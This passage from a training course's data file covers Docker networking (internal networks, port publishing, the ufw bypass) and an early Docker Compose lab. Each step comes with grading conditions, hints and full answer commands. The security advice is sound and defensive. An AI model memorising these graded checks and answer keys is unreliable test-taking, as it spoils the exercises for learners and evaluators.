innet(debug-db, backstage) && notinnet(debug-db, bridge) && boxis(debug-db, HostConfig.PortBindings, {})",see:{t:"A network without a way out",id:"s-a-network-without-a-way-out"},near:[{k:"if",cond:"running(debug-db) && !boxis(debug-db, HostConfig.PortBindings, {})",html:"The port is still published. Leave <code>-p</code> away."},{k:"if",cond:"innet(debug-db, bridge)",html:"debug-db is in the default network, too. Make it new with <code>--network backstage</code>, or disconnect it from <code>bridge</code>."},{k:"if",cond:"box(debug-db) && !running(debug-db)",html:"It has stopped. <code>docker logs debug-db</code> says that it wants a password."}],hints:["Remove it, and start it again with <code>--network backstage</code>, without <code>-p</code>.","PostgreSQL needs a password: <code>-e POSTGRES_PASSWORD=...</code>. Choose a better one than test.","<code>docker rm -f debug-db</code>, <code>docker run -d --name debug-db --network backstage -e POSTGRES_PASSWORD=Quay-Lantern-42 postgres:16-alpine</code>"],learnHtml:"The open port belongs to the old container, and cannot be changed. So replace it. Without <code>-p</code>, no door from outside is opened. The data was only for a test.",answer:{cmds:["docker rm -f debug-db","docker run -d --name debug-db --network backstage -e POSTGRES_PASSWORD=Quay-Lantern-42 postgres:16-alpine"]},titleHtml:"Replace <code>debug-db</code> by a container that is only in <code>backstage</code>, and publishes nothing"},{id:"bridge",title:"`api` needs the database. Connect it to `backstage` as well, and ping `debug-db` from `api`",type:"simulated_state",condition:'innet(api, backstage) && innet(api, harbour) && ping-ok == "api debug-db"',see:{t:"A network without a way out",id:"s-a-network-without-a-way-out"},near:[{k:"if",cond:"innet(api, backstage) && !innet(api, harbour)",html:"<code>api</code> has lost its way to the cache. Connect it to <code>harbour</code>, too."},{k:"if",cond:"innet(api, backstage)",html:"Connected. Now test it: <code>docker exec api ping -c 1 debug-db</code>."}],hints:["Use <code>docker network connect</code> once more.","Then test the name from inside <code>api</code>.","<code>docker network connect backstage api</code>, <code>docker exec api ping -c 1 debug-db</code>"],learnHtml:"<code>api</code> may be in two networks at the same time. So it can reach the cache in one and the database in the other, and it is the only one who can.",answer:{cmds:["docker network connect backstage api","docker exec api ping -c 1 debug-db"]},titleHtml:"<code>api</code> needs the database. Connect it to <code>backstage</code> as well, and ping <code>debug-db</code> from <code>api</code>"},{id:"alone",title:"Run `ip a` in an `alpine:3.20` container without any network. How many network cards does it show?",type:"answer_submitted",prompt:"Number",accept:["1","one"],see:{t:"Networks of docker",id:"s-networks-of-docker"},near:[{k:"ans",v:"0",html:"<code>lo</code> is there, the card with which a computer talks to itself. Count it, too."}],hints:["The option is <code>--network none</code>.","<code>docker run --rm --network none alpine:3.20 ip a</code>. Count the numbered entries.","Only <strong>1</strong>: <code>lo</code>, the container itself."],learnHtml:"Some programs need no network at all, for example a converter for files from strangers. With <code>none</code>, they cannot call home, whatever they contain.",answer:{v:"1"},titleHtml:"Run <code>ip a</code> in an <code>alpine:3.20</code> container without any network. How many network cards does it show?"},{id:"host",title:"Start `docker run --name probe --network host nginx:1.27-alpine`. It ends at once. Which port was taken already?",type:"answer_submitted",prompt:"Port",accept:["80"],see:{t:"Networks of docker",id:"s-networks-of-docker"},near:[{k:"ans",v:"8080",html:"That is the API. nginx wants another port. Read the message."}],hints:["Run the command, and read the last lines.","Look for &quot;bind() to 0.0.0.0:&quot;, and &quot;failed&quot;.","nginx could not use port <strong>80</strong>, because the nginx of files01 is there. With its own network, that would be no problem."],learnHtml:"The other extreme is <code>host</code>: no separation at all. The container sees all cards and ports of files01. nginx wants its usual port, and there is somebody already.",answer:{v:"80"},titleHtml:"Start <code>docker run --name probe --network host nginx:1.27-alpine</code>. It ends at once. Which port was taken already?"}],flags:[],quiz:[{id:"q1",prompt:"Two containers cannot find each other by name. What is the usual reason?",options:["The names are too short","They use the default bridge network","They need the same image","Names have to be registered at a provider"],correct:1,explanation:"Docker's DNS server works only in networks that you make yourself. That is one of the reasons why the default bridge is not recommended for real use.",promptHtml:"Two containers cannot find each other by name. What is the usual reason?",optionsHtml:["The names are too short","They use the default bridge network","They need the same image","Names have to be registered at a provider"],explHtml:"Docker&#39;s DNS server works only in networks that you make yourself. That is one of the reasons why the default bridge is not recommended for real use."},{id:"q2",prompt:"Two containers are in the same network of your own. Do they need `-p` to talk to each other?",options:["No, but only if they use the same image or the same port","No, inside a network all ports are reachable","Yes, both of them need it","Yes, but only the one that is the server"],correct:1,explanation:"`-p` opens a door from outside. A database that only other containers use needs no published port.",promptHtml:"Two containers are in the same network of your own. Do they need <code>-p</code> to talk to each other?",optionsHtml:["No, but only if they use the same image or the same port","No, inside a network all ports are reachable","Yes, both of them need it","Yes, but only the one that is the server"],explHtml:"<code>-p</code> opens a door from outside. A database that only other containers use needs no published port."},{id:"q3",prompt:"What does `-p 127.0.0.1:8080:80` do?",options:["Everybody on the internet can reach the port","The traffic is sent on to another host","Only containers of the same network can reach it","Only programs on the host can reach the port"],correct:3,explanation:"Without an address, docker uses 0.0.0.0, which means all network cards of the host.",promptHtml:"What does <code>-p 127.0.0.1:8080:80</code> do?",optionsHtml:["Everybody on the internet can reach the port","The traffic is sent on to another host","Only containers of the same network can reach it","Only programs on the host can reach the port"],explHtml:"Without an address, docker uses 0.0.0.0, which means all network cards of the host."},{id:"q4",prompt:"On a server, `ufw` blocks everything but SSH. You start a container with `-p 5432:5432`. Is the port closed from outside?",options:["Yes, ufw blocks it like all others","No, Docker's own rules go past ufw","Yes, until ufw is started again","It depends on the user in the image"],correct:1,explanation:"Docker passes packets on before they reach the rules of ufw. This has surprised many people. Publish on 127.0.0.1, or do not publish at all.",promptHtml:"On a server, <code>ufw</code> blocks everything but SSH. You start a container with <code>-p 5432:5432</code>. Is the port closed from outside?",optionsHtml:["Yes, ufw blocks it like all others","No, Docker&#39;s own rules go past ufw","Yes, until ufw is started again","It depends on the user in the image"],explHtml:"Docker passes packets on before they reach the rules of ufw. This has surprised many people. Publish on 127.0.0.1, or do not publish at all."},{id:"q5",prompt:"What does `--network host` mean?",options:["The container can only talk to the host, and to nobody else","The host uses the network of the container","The container gets the address of another computer","The container uses the network of the host"],correct:3,explanation:"It is fast, and it removes the protection. `-p` has no effect in this mode.",promptHtml:"What does <code>--network host</code> mean?",optionsHtml:["The container can only talk to the host, and to nobody else","The host uses the network of the container","The container gets the address of another computer","The container uses the network of the host"],explHtml:"It is fast, and it removes the protection. <code>-p</code> has no effect in this mode."}],groups:[{title:"Names",checks:["fail","byip","create","join","visits","dns"]},{title:"Doors",checks:["local","whose","internal","move","bridge"]},{title:"The two extremes",checks:["alone","host"]}],walk:`<ol>
<li><code>docker exec api ping -c 1 cache</code>: bad address</li>
<li><code>docker inspect cache</code>: 172.17.0.2</li>
<li><code>docker network create harbour</code></li>
<li><code>docker network connect harbour cache</code>, <code>docker network connect harbour api</code></li>
<li><code>curl localhost:8080/count</code></li>
<li><code>docker exec api cat /etc/resolv.conf</code>: 127.0.0.11</li>
<li><code>docker rm -f api</code>, <code>docker run -d --name api --network harbour -p 127.0.0.1:8080:8080 -e CACHE_HOST=cache registry.harbourline.lab/berth-api:1.5</code></li>
<li><code>docker ps</code>: debug-db with 0.0.0.0:5432</li>
<li><code>docker network create --internal backstage</code></li>
<li><code>docker rm -f debug-db</code>, <code>docker run -d --name debug-db --network backstage -e POSTGRES_PASSWORD=test postgres:16-alpine</code></li>
<li><code>docker network connect backstage api</code>, <code>docker exec api ping -c 1 debug-db</code></li>
<li><code>docker run --rm --network none alpine:3.20 ip a</code>: only lo</li>
<li>Port 80 belongs to the nginx of files01</li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>How docker connects containers</li>
<li>Why names work in one network and not in another</li>
<li>How to publish a port, and for whom</li>
<li>How to lock a service away, and how to look for faults</li>
</ul>
<h2 id="s-networks-of-docker">Networks of docker</h2>
<p>Each container has its own network card, address and ports. Docker plugs them into virtual switches, called <strong>networks</strong>.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Network</th>
<th>Meaning</th>
</tr>
</thead>
<tbody><tr>
<td><code>bridge</code></td>
<td>The default. Every container without <code>--network</code> lands here</td>
</tr>
<tr>
<td>your own, <code>docker network create harbour</code></td>
<td>For containers that belong together</td>
</tr>
<tr>
<td><code>host</code></td>
<td>No separation: the container uses the network of the host</td>
</tr>
<tr>
<td><code>none</code></td>
<td>No network at all</td>
</tr>
</tbody></table></div>
<p><code>bridge</code> is also the name of the <strong>driver</strong>, the kind of network. Your own networks have it, too. On the host, you can see them with <code>ip a</code>: <code>docker0</code> is the default bridge, and the others are called <code>br-...</code>.</p>
<h2 id="s-names">Names</h2>
<p>In a network of your own, docker runs a small DNS server. Every container can reach the others <strong>by name</strong>. In the default bridge, this does not work: there you would need the IP address, and that changes with every new container.</p>
<div class="md-t"><table>
<thead>
<tr>
<th></th>
<th>Default bridge</th>
<th>Your own network</th>
</tr>
</thead>
<tbody><tr>
<td>Containers find each other by name</td>
<td>no</td>
<td>yes</td>
</tr>
<tr>
<td>Who is in it?</td>
<td>Everything without <code>--network</code>, also strangers</td>
<td>Only what you put there</td>
</tr>
<tr>
<td>Join and leave while running</td>
<td>-</td>
<td><code>docker network connect</code>, <code>disconnect</code></td>
</tr>
</tbody></table></div>
<p>So the first rule is: <strong>make a network for every application</strong>.</p>
<pre><code>docker network create harbour
docker run -d --name cache --network harbour redis:7-alpine
docker network connect harbour api          for a container that is running already
docker network inspect harbour              who is in it?
</code></pre>
<p>Inside such a container, <code>/etc/resolv.conf</code> names the server <code>127.0.0.11</code>. This is docker&#39;s own DNS.</p>
<h2 id="s-published-ports">Published ports</h2>
<p>Inside a network, containers reach all ports of each other. No option is needed. <code>-p</code> opens a door <strong>from outside</strong> to a container.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Option</th>
<th>Who can use the port</th>
</tr>
</thead>
<tbody><tr>
<td>no <code>-p</code></td>
<td>Only containers in the same network, and the host</td>
</tr>
<tr>
<td><code>-p 127.0.0.1:8080:80</code></td>
<td>Only programs on the host</td>
</tr>
<tr>
<td><code>-p 8080:80</code></td>
<td>Everybody who can reach the host, on all its network cards (0.0.0.0)</td>
</tr>
</tbody></table></div>
<p><code>docker ps</code> shows this in the column PORTS. An entry like <code>5432/tcp</code> without an arrow is only a note from the image.</p>
<blockquote>
<p><strong>A trap with firewalls.</strong> Docker writes its own rules for published ports. On Ubuntu, <code>ufw</code> does not see this traffic: a port that you publish with <code>-p 5432:5432</code> is open to the outside, even when ufw forbids everything. So publish only what must be public, and use <code>127.0.0.1</code> for the rest.</p>
</blockquote>
<h2 id="s-a-network-without-a-way-out">A network without a way out</h2>
<pre><code>docker network create --internal backstage
</code></pre>
<p>Containers in an <strong>internal</strong> network reach each other, but not the internet and not the office. For a database, that is perfect: it does not need to call anybody. If somebody breaks in, they cannot send the data out directly.</p>
<p>A container can be in several networks. The API is in <code>harbour</code> and in <code>backstage</code>, and is the only connection between the two:</p>
<pre><code> files01 --127.0.0.1:8080--&gt;  api  &lt;--harbour--&gt;  cache
                               |
                           backstage
                               |
                           debug-db
</code></pre>
<p>This is segmentation again, like with virtual machines in lab 3.</p>
<h2 id="s-look-for-faults">Look for faults</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Question</th>
<th>Command</th>
</tr>
</thead>
<tbody><tr>
<td>Which networks and addresses?</td>
<td><code>docker inspect api</code>, <code>docker network inspect harbour</code></td>
</tr>
<tr>
<td>Does the name work?</td>
<td><code>docker exec api ping -c 1 cache</code></td>
</tr>
<tr>
<td>Does the port answer?</td>
<td><code>docker exec api wget -qO- http://web:80</code></td>
</tr>
<tr>
<td>The image has no tools?</td>
<td><code>docker run --rm --network container:api alpine:3.20 ip a</code></td>
</tr>
</tbody></table></div>
<p>The last line is a nice trick: a second container with all your tools joins the network of the first one, and sees exactly what it sees.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Message</th>
<th>Meaning</th>
</tr>
</thead>
<tbody><tr>
<td><code>bad address &#39;cache&#39;</code></td>
<td>The name is unknown: wrong network, or a spelling mistake</td>
</tr>
<tr>
<td><code>Connection refused</code></td>
<td>The computer is there, but nobody listens on this port</td>
</tr>
<tr>
<td>No answer, timeout</td>
<td>No way there, or a firewall</td>
</tr>
</tbody></table></div>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://docs.docker.com/engine/network/" target="_blank" rel="noopener noreferrer">Networking overview, Docker documentation</a></li>
<li><a href="https://docs.docker.com/engine/network/drivers/bridge/" target="_blank" rel="noopener noreferrer">Bridge networks</a></li>
<li><a href="https://docs.docker.com/engine/network/packet-filtering-firewalls/" target="_blank" rel="noopener noreferrer">Docker and firewalls, with ufw</a></li>
</ul>
`,module:"07-virtualisation",rabbits:[{id:"sevenofnine",title:"Seven spokes",story:"When one computer is not enough, companies let Kubernetes look after their containers. At Google, it began as Project Seven of Nine, after a character of Star Trek who had left the Borg. Borg was the name of the older system inside Google. That is why the wheel in the logo has seven spokes.",clue:"Ask this computer for the big brother of docker: `kubectl`, or its long name.",when:"tried(/kubectl|kubernetes|k8s/i)",link:["The Kubernetes origin story, Google","https://cloud.google.com/blog/products/containers-kubernetes/from-google-to-the-world-the-kubernetes-origin-story"],clueHtml:"Ask this computer for the big brother of docker: <code>kubectl</code>, or its long name."},{id:"antirez",title:"The demo that ran away",story:"Redis was written in 2009 by Salvatore Sanfilippo from Sicily, because his web statistics were too slow. For years, many servers had it open on the internet without a password. Attackers did not even need a trick: they could ask it to write a file for them.",clue:"Talk to the cache directly: use `redis-cli` in the container `cache`.",when:"tried(/redis-cli/)",link:["Redis","https://en.wikipedia.org/wiki/Redis"],clueHtml:"Talk to the cache directly: use <code>redis-cli</code> in the container <code>cache</code>."},{id:"blackpearl",title:"Knock, knock",story:"Postgres has port 5432, Redis has 6379. Ask your phone keypad about the second one: the author chose the keys for MERZ, after Alessia Merz, a showgirl on Italian television. Among his friends, merz had become a word for clever nonsense.",clue:"Look up the port of the cache: ask `docker port`, `grep` or `ss` for `6379`.",when:"tried(/6379/)",link:["Salvatore Sanfilippo","https://en.wikipedia.org/wiki/Salvatore_Sanfilippo"],clueHtml:"Look up the port of the cache: ask <code>docker port</code>, <code>grep</code> or <code>ss</code> for <code>6379</code>."}]},{schema_version:1,id:"10-compose",title:"One file, many containers",summary:"Describe a whole application in one file. Start it, change it, stop it and repair it with a single command.",track:"core",difficulty:"intermediate",estimated_minutes:60,tags:["docker","compose","yaml","healthcheck","configuration"],objectives:["Read and write a compose file","Let services find each other","Keep a password out of the file","Start things in the right order with a health check","Read the errors of compose and repair a file"],standards:{nist:["SP 800-190"],cwe:["CWE-798"],cis:["Control 4"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["containers"],world:{admin:!0},apps:["terminal","editor","boxview","guide"],open:["terminal"],banner:!1,notify:{title:"Four commands on a sticky note",body:"From Martin: whenever files01 restarts, I type four long docker commands from a sticky note. Last week I forgot one option, and the ships were gone. There must be a better way. The start of one is in ~/berth.",icon:"report"},files:[{path:"/home/learner/berth/compose.yaml",content:`# The berth board. Martin
services:
  api:
    image: registry.harbourline.lab/berth-api:1.5
    ports:
      - "8080:8080"
`},{path:"/home/learner/berth/.env",mode:"600",content:`# Read by docker compose. Never put this file into Git.
DB_PASSWORD=Quay-Lantern-42
`},{path:"/home/learner/berth/sticky-note.txt",content:`docker network create berth
docker run -d --name cache --network berth redis:7-alpine
docker run -d --name db --network berth -v dbdata:/var/lib/postgresql/data -e POSTGRES_PASSWORD=... postgres:16-alpine
docker run -d --name api --network berth -p 8080:8080 -e CACHE_HOST=cache -e DB_HOST=db -e DB_PASSWORD=... registry.harbourline.lab/berth-api:1.5
`},{path:"/home/learner/tug/compose.yaml",content:`# Page of the tug crew. It never started. Lily
services:
  page:
    image: nginx:1.27-alpine
     ports:
      - "80:80"
    volumes:
      - pages:/usr/share/nginx/html
`}],docker:{images:["registry.harbourline.lab/berth-api:1.5","redis:7-alpine","postgres:16-alpine","nginx:1.27-alpine"],ago:2}},checks:[{id:"up",title:"Go to `~/berth`, read `compose.yaml`, and start what it describes, in the background",type:"simulated_state",condition:"running(berth-api-1)",see:{t:"The idea",id:"s-the-idea"},near:[{k:"cmd",re:"docker-compose",fl:"",html:"That is the old program. Today it is <code>docker compose</code>, with a space."},{k:"cmd",re:"docker compose up$",fl:"",html:"Without <code>-d</code>, the logs fill your window. Ctrl+C stops everything. Start again with <code>-d</code>."},{k:"cmd",re:"docker compose",fl:"",html:"&quot;no configuration file provided&quot;? Compose looks in the folder where you are. <code>cd ~/berth</code> first."}],hints:["Change into the folder with <code>cd</code>, and read the file with <code>cat</code>.","The command is <code>docker compose up</code>. With <code>-d</code>, it runs in the background, like in <code>docker run -d</code>.","<code>cd ~/berth</code>, <code>docker compose up -d</code>"],learnHtml:"Martin has begun with one service. The file says what should run, and compose makes it so. In a project folder, it finds <code>compose.yaml</code> by itself.",answer:{cmds:["cd ~/berth","cat compose.yaml","docker compose up -d"]},titleHtml:"Go to <code>~/berth</code>, read <code>compose.yaml</code>, and start what it describes, in the background"},{id:"name",title:"You gave no name. How did compose call the container?",type:"answer_submitted",prompt:"Name",accept:["berth-api-1"],see:{t:"What compose makes",id:"s-what-compose-makes"},near:[{k:"ans",v:"api",html:"That is the name of the service, in the file. The container has a longer name."},{k:"ans",v:"berth",html:"That is the project. The container has a longer name."}],hints:["<code>docker compose ps</code> lists the containers of this project.","Look at the first column.","The container is called <strong>berth-api-1</strong>."],learnHtml:"Compose builds the name from the project, the service, and a number. The project is called like its folder. So two projects may both have a service <code>api</code>.",answer:{v:"berth-api-1"},titleHtml:"You gave no name. How did compose call the container?"},{id:"net",title:"Compose also made a network for the project. What is its name?",type:"answer_submitted",prompt:"Name",accept:["berth_default"],see:{t:"What compose makes",id:"s-what-compose-makes"},near:[{k:"ans",v:"bridge",html:"That is the default network of docker. Compose makes a new one for each project."}],hints:["Which command lists networks?","<code>docker network ls</code>. Look for the name of the project.","The network is <strong>berth_default</strong>."],learnHtml:"Nobody asked for a network, but there is one. All services of the project are in it, and find each other by name. That was much typing in the last lab.",answer:{v:"berth_default"},titleHtml:"Compose also made a network for the project. What is its name?"},{id:"cache",title:"Add a service `cache` with `redis:7-alpine`, and give `api` the variable `CACHE_HOST`. Bring the project up again, and open `http://localhost:8080/count`",type:"simulated_state",condition:"running(berth-cache-1) && boxLike(berth-api-1, Config.Env, /CACHE_HOST=cache/) && web ~ /^200 .*\\/count .*visits/",see:{t:"The file",id:"s-the-file"},near:[{k:"if",cond:"running(berth-cache-1) && !boxLike(berth-api-1, Config.Env, /CACHE_HOST=cache/)",html:"The cache runs. But <code>api</code> does not know about it: it needs <code>environment:</code> with <code>CACHE_HOST: cache</code>. Then <code>up -d</code> again."},{k:"if",cond:"running(berth-cache-1) && boxLike(berth-api-1, Config.Env, /CACHE_HOST=cache/)",html:"Both are ready. Open the page: <code>curl localhost:8080/count</code>."},{k:"if",cond:"has(/home/learner/berth/compose.yaml, /redis/) && !running(berth-cache-1)",html:"The file knows the cache now. Tell compose: <code>docker compose up -d</code>. If it reports an error, look at the indentation."},{k:"cmd",re:"docker compose restart",fl:"",html:"<code>restart</code> does not read the file again. Use <code>up -d</code>."}],hints:["Open the file in the editor, or with <code>nano</code>. <code>cache:</code> begins under the &quot;a&quot; of <code>api:</code>.","<code>api</code> gets <code>environment:</code> with one line below it, <code>CACHE_HOST: cache</code>. The new service has only one line, <code>image: redis:7-alpine</code>.","The answer below writes the whole file. After that: <code>docker compose up -d</code>, <code>curl localhost:8080/count</code>"],learnHtml:"Now the first line of the sticky note: the cache. A second service stands at the same depth as <code>api</code>. The variable goes into the service that needs it. Then type <code>up -d</code> again: compose changes only what is different.",answer:{cmds:[`printf 'services:\\n  api:\\n    image: registry.harbourline.lab/berth-api:1.5\\n    ports:\\n      - "8080:8080"\\n    environment:\\n      CACHE_HOST: cache\\n  cache:\\n    image: redis:7-alpine\\n' > ~/berth/compose.yaml`,"docker compose up -d","curl localhost:8080/count"]},titleHtml:"Add a service <code>cache</code> with <code>redis:7-alpine</code>, and give <code>api</code> the variable <code>CACHE_HOST</code>. Bring the project up again, and open <code>http://localhost:8080/count</code>"},{id:"db",title:"Add the database: a service `db` with `postgres:16-alpine` and a volume `dbdata`. Take the password from `.env`, for `db` and for `api`",detail:"`api` needs `DB_HOST` and `DB_PASSWORD`, `db` needs `POSTGRES_PASSWORD`. The data of PostgreSQL is in `/var/lib/postgresql/data`.",type:"simulated_state",condition:"running(berth-db-1) && volume(berth_dbdata) && boxLike(berth-db-1, Mounts, /berth_dbdata/) && boxLike(berth-api-1, Config.Env, /DB_HOST=db/) && boxLike(berth-api-1, Config.Env, /DB_PASSWORD=Quay-Lantern-42/) && !has(/home/learner/berth/compose.yaml, /Quay-Lantern/)",see:{t:"Settings and passwords",id:"s-settings-and-passwords"},near:[{k:"if",cond:"has(/home/learner/berth/compose.yaml, /Quay-Lantern/)",html:"The password is written in the file. Replace it by <code>${DB_PASSWORD}</code>. Compose takes it from <code>.env</code>."},{k:"if",cond:"has(/home/learner/berth/compose.yaml, /postgres:16/) && !has(/home/learner/berth/compose.yaml, /^volumes:/m)",html:"The end of the file needs a block <code>volumes:</code> with <code>dbdata:</code> in it, at the left edge."},{k:"if",cond:"box(berth-db-1) && !boxLike(berth-db-1, Mounts, /berth_dbdata/)",html:"The database runs without the volume <code>dbdata</code>. Its data would be lost with the container."},{k:"if",cond:"running(berth-db-1) && !boxLike(berth-api-1, Config.Env, /DB_HOST=db/)",html:"The database runs, but <code>api</code> does not know its name. It needs <code>DB_HOST: db</code>."},{k:"if",cond:"box(berth-db-1) && !running(berth-db-1)",html:"<code>db</code> has stopped. Read <code>docker compose logs db</code>. Usually <code>POSTGRES_PASSWORD</code> is missing."}],hints:["A named volume appears twice: under <code>db</code>, and at the very end, at the left edge, under <code>volumes:</code>.","<code>db</code> gets <code>POSTGRES_PASSWORD: ${DB_PASSWORD}</code> and <code>- dbdata:/var/lib/postgresql/data</code>. <code>api</code> gets <code>DB_HOST: db</code> and <code>DB_PASSWORD: ${DB_PASSWORD}</code>.","The answer below writes the whole file. After that: <code>docker compose up -d</code>"],learnHtml:"The database needs three things: a password, a volume, and somebody who talks to it. Compose puts the value from <code>.env</code> where the file says <code>${DB_PASSWORD}</code>. So the password is not in the file that everybody sees.",answer:{cmds:["printf 'services:\\n  api:\\n    image: registry.harbourline.lab/berth-api:1.5\\n    ports:\\n      - \"8080:8080\"\\n    environment:\\n      CACHE_HOST: cache\\n      DB_HOST: db\\n      DB_PASSWORD: ${DB_PASSWORD}\\n  cache:\\n    image: redis:7-alpine\\n  db:\\n    image: postgres:16-alpine\\n    environment:\\n      POSTGRES_PASSWORD: ${DB_PASSWORD}\\n    volumes:\\n      - dbdata:/var/lib/postgresql/data\\nvolumes:\\n  dbdata:\\n' > ~/berth/compose.yaml","docker compose up -d"]},titleHtml:"Add the database: a service <code>db</code> with <code>postgres:16-alpine</code> and a volume <code>dbdata</code>. Take the password from <code>.env</code>, for <code>db</code> and for <code>api</code>",detailHtml:"<code>api</code> needs <code>DB_HOST</code> and <code>DB_PASSWORD</code>, <code>db</code> needs <code>POSTGRES_PASSWORD</code>. The data of PostgreSQL is in <code>/var/lib/postgresql/data</code>."},{id:"logs",title:"`api` was faster than the database. Read in its logs how it had to wait",type:"simulated_state",condition:"typed(/^(sudo )?docker compose .*logs/)",see:{t:"The right order",id:"s-the-right-order"},near:[{k:"cmd",re:"^(sudo )?docker logs",fl:"",html:"That works, too, with the name berth-api-1. With compose, the name of the service is enough: <code>docker compose logs api</code>."}],hints:["The command is like <code>docker logs</code>, but with the name of the service.","<code>docker compose logs</code>, and then <code>api</code>.","<code>docker compose logs api</code>. Look for lines with WARN: the database is not there yet."],learnHtml:"Compose has started everything at the same moment. The API was awake in an instant, and the database needed some seconds. Programs show such things in their logs.",answer:{cmds:["docker compose logs api"]},titleHtml:"<code>api</code> was faster than the database. Read in its logs how it had to wait"},{id:"health",title:"Give `db` a health check with `pg_isready`, and let `api` wait until `db` is healthy",type:"simulated_state",condition:"healthy(berth-db-1) && running(berth-api-1) && has(/home/learner/berth/compose.yaml, /service_healthy/)",see:{t:"The right order",id:"s-the-right-order"},near:[{k:"if",cond:"healthy(berth-db-1) && !has(/home/learner/berth/compose.yaml, /service_healthy/)",html:"<code>db</code> is healthy. Now <code>api</code> has to wait for it: <code>depends_on:</code> with <code>condition: service_healthy</code>."},{k:"if",cond:"has(/home/learner/berth/compose.yaml, /healthcheck/) && !healthy(berth-db-1)",html:"Type <code>docker compose up -d</code>, wait some seconds, and look at <code>docker compose ps</code>. If <code>db</code> never gets healthy, check the test command."}],hints:["<code>pg_isready</code> is a small program in the image of PostgreSQL. It exits with 0 when the database accepts visitors.","<code>db</code> gets <code>healthcheck:</code> with <code>test: [&quot;CMD-SHELL&quot;, &quot;pg_isready -U postgres&quot;]</code>. <code>api</code> gets <code>depends_on:</code>, <code>db:</code>, <code>condition: service_healthy</code>, each two spaces deeper.","The answer below writes the whole file. After that: <code>docker compose up -d</code>, <code>docker compose ps</code>"],learnHtml:"This API is patient, and tries again. Many programs give up and stop. A health check tells compose when the database really answers, and <code>depends_on</code> lets <code>api</code> wait for that.",answer:{cmds:['printf \'services:\\n  api:\\n    image: registry.harbourline.lab/berth-api:1.5\\n    ports:\\n      - "8080:8080"\\n    environment:\\n      CACHE_HOST: cache\\n      DB_HOST: db\\n      DB_PASSWORD: ${DB_PASSWORD}\\n    depends_on:\\n      db:\\n        condition: service_healthy\\n  cache:\\n    image: redis:7-alpine\\n  db:\\n    image: postgres:16-alpine\\n    environment:\\n      POSTGRES_PASSWORD: ${DB_PASSWORD}\\n    volumes:\\n      - dbdata:/var/lib/postgresql/data\\n    healthcheck:\\n      test: ["CMD-SHELL", "pg_isready -U postgres"]\\n      interval: 5s\\n      retries: 5\\nvolumes:\\n  dbdata:\\n\' > ~/berth/compose.yaml',"docker compose up -d","docker compose ps"]},titleHtml:"Give <code>db</code> a health check with <code>pg_isready</code>, and let <code>api</code> wait until <code>db</code> is healthy"},{id:"ship",title:"A ship arrives. Send `ship=Skua` and `berth=3` to `http://localhost:8080/berths`. Then find it in the table `berths`, with `psql` in the service `db`",type:"simulated_state",condition:"typed(/docker compose .*exec .*db .*psql.*berths/i) && involLike(berth_dbdata, base/cluster.json, /Skua/)",see:{t:"Daily work",id:"s-daily-work"},near:[{k:"cmd",re:"docker exec",fl:"",html:"That works with the long name. Try it with compose: <code>docker compose exec db ...</code>."},{k:"cmd",re:"exec db psql -c",fl:"",html:"Without <code>-U postgres</code>, psql uses the name of the user in the container, <code>root</code>. The database does not know root."}],hints:["<code>curl -d</code> sends data with POST. You need it twice, once for each field.","For the second part: <code>docker compose exec db psql -U postgres -c &quot;...&quot;</code>, with a question in SQL.","<code>curl -d ship=Skua -d berth=3 localhost:8080/berths</code>, <code>docker compose exec db psql -U postgres -c &quot;select * from berths&quot;</code>"],learnHtml:"The API takes new ships with POST, and writes them into the table <code>berths</code>. <code>docker compose exec</code> runs a command in a service, here the client <code>psql</code>.",answer:{cmds:["curl -d ship=Skua -d berth=3 localhost:8080/berths",'docker compose exec db psql -U postgres -c "select * from berths"']},titleHtml:"A ship arrives. Send <code>ship=Skua</code> and <code>berth=3</code> to <code>http://localhost:8080/berths</code>. Then find it in the table <code>berths</code>, with <code>psql</code> in the service <code>db</code>"},{id:"down",title:"Take the whole project down. The data must stay",type:"simulated_state",condition:"nobox(berth-api-1) && nobox(berth-db-1) && nobox(berth-cache-1) && nonetwork(berth_default) && volume(berth_dbdata)",after:"ship",see:{t:"Daily work",id:"s-daily-work"},near:[{k:"if",cond:"nobox(berth-db-1) && novolume(berth_dbdata)",html:"The volume is gone, and the ships with it. That was <code>-v</code>. Bring the project up, send Skua again, and take it down without <code>-v</code>."},{k:"cmd",re:"docker compose stop",fl:"",html:"<code>stop</code> leaves the containers there. <code>down</code> removes them."}],hints:["It is the opposite of <code>up</code>.","Do <strong>not</strong> add <code>-v</code>. That would delete the volumes, too.","<code>docker compose down</code>"],learnHtml:"<code>down</code> removes the containers and the network. Nothing is left running. The volume stays, because compose never deletes data without being asked.",answer:{cmds:["docker compose down"]},titleHtml:"Take the whole project down. The data must stay"},{id:"again",title:"And up again, with one command. Is Skua still in the list of the API?",type:"simulated_state",condition:"running(berth-api-1) && web ~ /^200 .*\\/berths .*Skua/",after:"down",see:{t:"Daily work",id:"s-daily-work"},near:[{k:"if",cond:"running(berth-api-1)",html:"It runs. Now ask for the list: <code>curl localhost:8080/berths</code>. Skua has to be in it."}],hints:["You know this command.","Then ask the API: <code>curl localhost:8080/berths</code>.","<code>docker compose up -d</code>, <code>curl localhost:8080/berths</code>"],learnHtml:"Here is the sticky note of Martin, in five words. New containers, the old volume, the old data.",answer:{cmds:["docker compose up -d","curl localhost:8080/berths"]},titleHtml:"And up again, with one command. Is Skua still in the list of the API?"},{id:"scale",title:"Monday morning needs three copies of `api`. One port cannot serve three containers, so publish the range `8080-8082`, and start three",type:"simulated_state",condition:"running(berth-api-1) && running(berth-api-2) && running(berth-api-3)",see:{t:"Daily work",id:"s-daily-work"},near:[{k:"if",cond:"!has(/home/learner/berth/compose.yaml, /8080-808\\d/)",html:"All three want port 8080. Write a range into the file: <code>&quot;8080-8082:8080&quot;</code>."}],hints:["Change <code>&quot;8080:8080&quot;</code> in the file to a range on the left side.","The line is <code>- &quot;8080-8082:8080&quot;</code>. The option is <code>--scale api=3</code>.","<code>sed -i &#39;s/8080:8080/8080-8082:8080/&#39; compose.yaml</code>, <code>docker compose up -d --scale api=3</code>"],learnHtml:"Several containers can share the work. All of them use the same database. But a port of files01 belongs to one container only, so each copy needs its own.",answer:{cmds:["sed -i 's/8080:8080/8080-8082:8080/' 